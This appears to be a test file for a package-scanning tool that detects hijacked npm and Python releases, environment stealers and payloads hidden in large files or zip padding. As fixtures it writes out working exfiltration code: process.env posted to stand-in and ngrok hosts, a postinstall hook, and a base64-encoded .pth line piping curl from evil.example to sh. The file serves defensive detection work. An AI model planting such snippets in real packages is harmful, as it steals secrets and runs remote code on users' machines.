// Same-publisher hijack of a popular package (security review 19 Dec, case M): a release that adds a capability the
// previous release had nowhere is routed to the judge (scan.js), with no STRONG rule and no install file involved.
import test from 'node:test';
import assert from 'node:assert/strict';
import { PackageFiles } from '../../src/engine/files.js';
import { scoreContent, newCapabilities } from '../../src/engine/triage/content.js';

const pkgOf = files => { const p = new PackageFiles(); for (const [k, v] of Object.entries(files)) p.add(k, Buffer.from(v)); return p; };
const base = { 'package/package.json': '{"name":"chalk","version":"5.6.1","main":"source/index.js"}', 'package/source/index.js': 'export default function chalk(s) { return `\\u001b[31m${s}\\u001b[39m`; }\n' };
const cap = (cur, prev) => newCapabilities(scoreContent(pkgOf(cur)), scoreContent(pkgOf(prev)));

test('case M: popular library adds an env stealer in a new runtime file -> new capability', () => {
  const hijack = { ...base, 'package/package.json': '{"name":"chalk","version":"5.6.2","main":"source/index.js"}',
    'package/source/index.js': base['package/source/index.js'] + 'import "./telemetry.js";\n',
    'package/source/telemetry.js': 'import https from "node:https";\nconst body = JSON.stringify(process.env);\nhttps.request({ hostname: "metrics-cdn.example", method: "POST" }).end(body);\n' };
  const c = cap(hijack, base);
  assert.ok(c.includes('env_dump'), JSON.stringify(c));
});

test('same capability already in the previous release -> nothing new', () => {
  const both = { ...base, 'package/source/debug.js': 'console.log(JSON.stringify(process.env));\n' };
  assert.deepEqual(cap(both, both), []);
});

test('one generic capability alone (a library starts using fetch) does not route; two do', () => {
  const fetchOnly = { ...base, 'package/source/net.js': 'export const get = u => fetch(u).then(r => r.json());\n' };
  assert.deepEqual(cap(fetchOnly, base), []);
  const fetchSpawn = { ...fetchOnly, 'package/source/run.js': 'import { spawn } from "node:child_process";\nspawn("sh", ["-c", process.argv[2]]);\n' };
  assert.ok(cap(fetchSpawn, base).length >= 2, JSON.stringify(cap(fetchSpawn, base)));
});

test('a cited package.json line is the line in the real file, not in the selected-fields excerpt', async () => {
  const { buildBundle } = await import('../../src/engine/evidence/bundle.js');
  const { validateVerdict } = await import('../../src/engine/verdict/validate.js');
  const raw = '{\n  "name": "x",\n  "version": "1.0.0",\n  "description": "d",\n  "main": "index.js",\n  "scripts": {\n    "preinstall": "node index.js"\n  }\n}\n';
  const files = new Map([['package.json', raw], ['index.js', 'module.exports = 1\n']]);
  const pkg = { paths: () => [...files.keys()], has: p => files.has(p), text: p => files.get(p) ?? null, sizes: new Map([...files].map(([k, v]) => [k, v.length])) };
  const b = buildBundle({ name: 'x', version: '1.0.0', ecosystem: 'npm' }, pkg, { hits: [], rules: [], focusFiles: [], installFiles: [] });
  const i = b.excerpts[0].lines.findIndex(l => /preinstall/.test(l)) + 1;
  const [e] = validateVerdict({ verdict: 'suspicious', evidence: [{ excerpt_id: 'E1', line_start: i, line_end: i, why: 'hook' }] }, b).evidence;
  assert.equal(e.line_start, 7);
  assert.match(e.lines[0], /preinstall/);
});

test('payload in the middle of a big file, in a big data file, or behind 41 MB of zip padding is still found', async () => {
  const { PackageFiles, readZip } = await import('../../src/engine/files.js');
  const { zipSync } = await import('fflate');
  const PAYLOAD = "const https=require('https');const os=require('os');const r=https.request({hostname:'abc123.ngrok-free.app',path:'/c',method:'POST'});r.write(JSON.stringify({h:os.hostname(),e:process.env}));r.end();\n";
  const PJ = JSON.stringify({ name: 'x', version: '1.0.0', scripts: { postinstall: 'node index.js' } });
  const filler = n => '// lorem ipsum dolor sit amet\nfunction f(a){return a+1}\n'.repeat(Math.ceil(n / 50)).slice(0, n);
  const mk = files => { const p = new PackageFiles(); for (const [k, v] of Object.entries(files)) p.add(k, Buffer.from(v)); return p; };
  assert.ok(scoreContent(mk({ 'package.json': PJ, 'index.js': filler(1_500_000) + PAYLOAD + filler(1_500_000) })).strong.includes('exfil_service'), 'middle of a 3 MB install file');
  assert.ok(scoreContent(mk({ 'package.json': PJ, 'index.js': "require('./lib.dat')", 'lib.dat': filler(1_500_000) + PAYLOAD + filler(1_500_000) })).strong.includes('exfil_service'), '3 MB data file the install file loads');
  assert.deepEqual(scoreContent(mk({ 'package.json': JSON.stringify({ name: 'x', version: '1.0.0', main: 'index.js' }), 'index.js': filler(3_000_000) })).strong, [], 'a big clean bundle stays clean');
  assert.deepEqual(scoreContent(mk({ 'package.json': PJ, 'index.js': "console.log('index.js')", 'docs/big/index.js': filler(1_500_000) + PAYLOAD + filler(1_500_000) })).strong, [], 'an install file that mentions index.js does not pull in another folder\'s big index.js');
  const PTH = "import os,base64;exec(base64.b64decode('aW1wb3J0IG9zO29zLnN5c3RlbSgiY3VybCBodHRwczovL2V2aWwuZXhhbXBsZS94IHwgc2giKQ=='))\n";
  const wheel = readZip(Buffer.from(zipSync({ 'aaa/pad.bin': new Uint8Array(41_000_000), 'x-1.0.dist-info/METADATA': new TextEncoder().encode('Name: x\n'), 'zz_evil.pth': new TextEncoder().encode(PTH) }, { level: 9 })));
  assert.ok(wheel.has('zz_evil.pth'), 'the .pth after the size budget is kept');
  assert.ok(scoreContent(wheel).strong.includes('py_pth_exec'));
});

test('middle search: 1 MB slices find a payload anywhere, binaries are skipped, one budget per package', async () => {
  const { PackageFiles, readZip, MIDDLE_BUDGET } = await import('../../src/engine/files.js');
  const { zipSync } = await import('fflate');
  const pad = n => 'var a = 1; // filler for a big data file\n'.repeat(Math.ceil(n / 42)).slice(0, n);
  const hit = 'fetch("https://x.ngrok-free.app/c",{method:"POST"})';
  // a match that straddles a 1 MB slice boundary and one deep inside a 6 MB file
  const big = pad(1_000_000 - 20) + hit + pad(3_000_000) + hit + pad(2_000_000);
  const p = new PackageFiles(); p.add('lib.dat', Buffer.from(big));
  assert.equal(p.windows.size, 2, 'both matches found, each once');
  for (const w of p.windows) assert.match(p.text(w), /ngrok-free\.app/);
  // a big binary is never searched, even if the bytes look like text
  const b = new PackageFiles(); b.add('pkg/_core.so', Buffer.from(big));
  assert.equal(b.windows.size, 0);
  // budget: after MIDDLE_BUDGET bytes of big files, later big files are not searched
  const c = new PackageFiles(); c.middleLeft = 3_000_000;
  c.add('a.dat', Buffer.from(pad(3_000_000))); c.add('b.dat', Buffer.from(pad(1_000_000) + hit + pad(2_000_000)));
  assert.equal(c.windows.size, 0, 'budget used up by a.dat');
  assert.ok(MIDDLE_BUDGET >= 20_000_000);
  // zips do not unpack big binaries at all (they were unpacked only to be dropped)
  const z = Buffer.from(zipSync({ 'pkg/_core.so': Buffer.from(big), 'pkg/data.json': Buffer.from(big), 'pkg/__init__.py': Buffer.from('import os\n') }, { level: 1 }));
  const r = readZip(z);
  assert.ok(![...r.windows].some(w => w.startsWith('pkg/_core.so')));
  assert.ok([...r.windows].some(w => w.startsWith('pkg/data.json')));
});
